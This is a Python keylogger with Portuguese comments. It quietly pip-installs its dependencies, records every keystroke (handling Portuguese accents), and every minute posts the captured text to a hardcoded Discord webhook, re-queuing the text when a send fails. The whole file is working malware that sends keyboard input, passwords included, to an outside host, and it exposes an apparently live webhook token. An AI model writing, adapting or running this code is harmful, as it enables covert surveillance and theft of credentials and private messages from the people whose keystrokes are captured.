# ==============================================================================
# --- MÓDULO DE AUTO-INSTALAÇÃO DE DEPENDÊNCIAS ---
# ==============================================================================
import sys
import subprocess
import os
def ensure_dependencies():
    """Verifica e instala as bibliotecas necessárias silenciosamente."""
    required_packages = ['pynput', 'requests']
    
    for package in required_packages:
        try:
            __import__(package)
        except ImportError:
            # Se a importação falhar, tenta instalar o pacote sem exibir output no console
            try:
                subprocess.check_call(
                    [sys.executable, "-m", "pip", "install", package],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL
                )
            except subprocess.CalledProcessError:
                # Em caso de falha na instalação, o script não pode continuar
                sys.exit(1)
# Executa a verificação e instalação no início
ensure_dependencies()
# ==============================================================================
# --- CORPO PRINCIPAL DO KEYLOGGER ---
# ==============================================================================
import threading
import time
from datetime import datetime
import requests
from pynput.keyboard import Listener, Key

def ensure_dependencies():
    return

class KeyLogger:
    """
    Classe que encapsula a lógica do keylogger, capturando teclas e
    enviando-as para um webhook do Discord em intervalos regulares.
    """
    def __init__(self, interval_seconds=60):
        self.current_text = ""
        self.pending_accent = ""
        self.lock = threading.Lock()
        self.interval = interval_seconds
        
        # URL do webhook para onde os dados serão enviados
        self.webhook_url = "https://discord.com/api/webhooks/1483035005797138516/YXOcYbgdwXmko7vYFkqcoR9NLDhKCEGoQ3LXmklzvrJJZ9WyffWEMR0zIrY9kC13fMHM"
        
        # Mapa para lidar com acentuação
        self.ACCENT_MAP = {
            '~': {'a': 'ã', 'o': 'õ', 'n': 'ñ', 'A': 'Ã', 'O': 'Õ'},
            '´': {'a': 'á', 'e': 'é', 'i': 'í', 'o': 'ó', 'u': 'ú', 'A': 'Á', 'E': 'É', 'I': 'Í', 'O': 'Ó', 'U': 'Ú'},
            '^': {'a': 'â', 'e': 'ê', 'o': 'ô', 'A': 'Â', 'E': 'Ê', 'O': 'Ô'},
            '`': {'a': 'à', 'A': 'À'},
            '¨': {'u': 'ü', 'U': 'Ü'}
        }
    def send_to_webhook(self):
        """
        Executada em uma thread, envia o log para o webhook do Discord.
        """
        while True:
            time.sleep(self.interval)
            
            log_to_send = ""
        
            # 1. Extraímos o texto e limpamos o buffer rapidamente usando o lock
            with self.lock:
                if self.current_text:
                    log_to_send = self.current_text
                    # Limpamos para não enviar duplicado na próxima iteração
                    self.current_text = ""

            # 2. Se houver o que enviar, fazemos a requisição FORA do lock
            if log_to_send:
                timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                
                payload = {
                    "embeds": [{
                        "title": "🔴 Log de Teclado Capturado",
                        "description": f"```\n{log_to_send}\n```",
                        "color": 15158332,
                        "footer": { "text": f"Capturado em: {timestamp} UTC" }
                    }]
                }
                
                try:
                    response = requests.post(self.webhook_url, json=payload, timeout=10)
                    
                    # Se falhar o envio, você pode decidir se devolve o texto ao buffer ou não
                    if response.status_code < 200 or response.status_code >= 300:
                        print(f"Erro Webhook: {response.status_code}")
                        with self.lock:
                            self.current_text = log_to_send + self.current_text # Tenta reenviar depois
                            
                except requests.exceptions.RequestException as e:
                    print(f"Erro de rede: {e}")
                    with self.lock:
                        # Adiciona de volta o que não foi enviado para tentar mais tarde
                        self.current_text = log_to_send + self.current_text


    def on_press(self, key):
        """Callback chamada para cada tecla pressionada."""
        with self.lock:
            try:
                char = key.char
                if char:
                    if self.pending_accent:
                        combined = self.ACCENT_MAP.get(self.pending_accent, {}).get(char, self.pending_accent + char)
                        self.current_text += combined
                        self.pending_accent = ""
                    elif char in self.ACCENT_MAP:
                        self.pending_accent = char
                    elif ord(char) >= 32:
                        self.current_text += char
            except AttributeError:
                if self.pending_accent:
                    self.current_text += self.pending_accent
                    self.pending_accent = ""
                
                special_keys = {
                    Key.space: " ", Key.enter: "\n", Key.backspace: "",
                    Key.tab: "\t", Key.delete: "[DEL]",
                    Key.print_screen: "[PRTSC]", Key.esc: "[ESC]"
                }
                if key in special_keys:
                    self.current_text += special_keys[key]
    def on_release(self, key):
        """Callback para quando uma tecla é solta (não faz nada aqui)."""
        pass

    def start(self):
        """Inicia as threads de captura e envio."""
        # Inicia a thread de envio de dados para o Discord em segundo plano
        sender_thread = threading.Thread(target=self.send_to_webhook, daemon=True)
        sender_thread.start()
        
        # Inicia o listener do teclado no thread principal
        with Listener(on_press=self.on_press, on_release=self.on_release) as listener:
            listener.join()


def main():
    """Função principal que inicializa e executa o keylogger."""
    ensure_dependencies()
    logger = KeyLogger()
    logger.start()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(0)
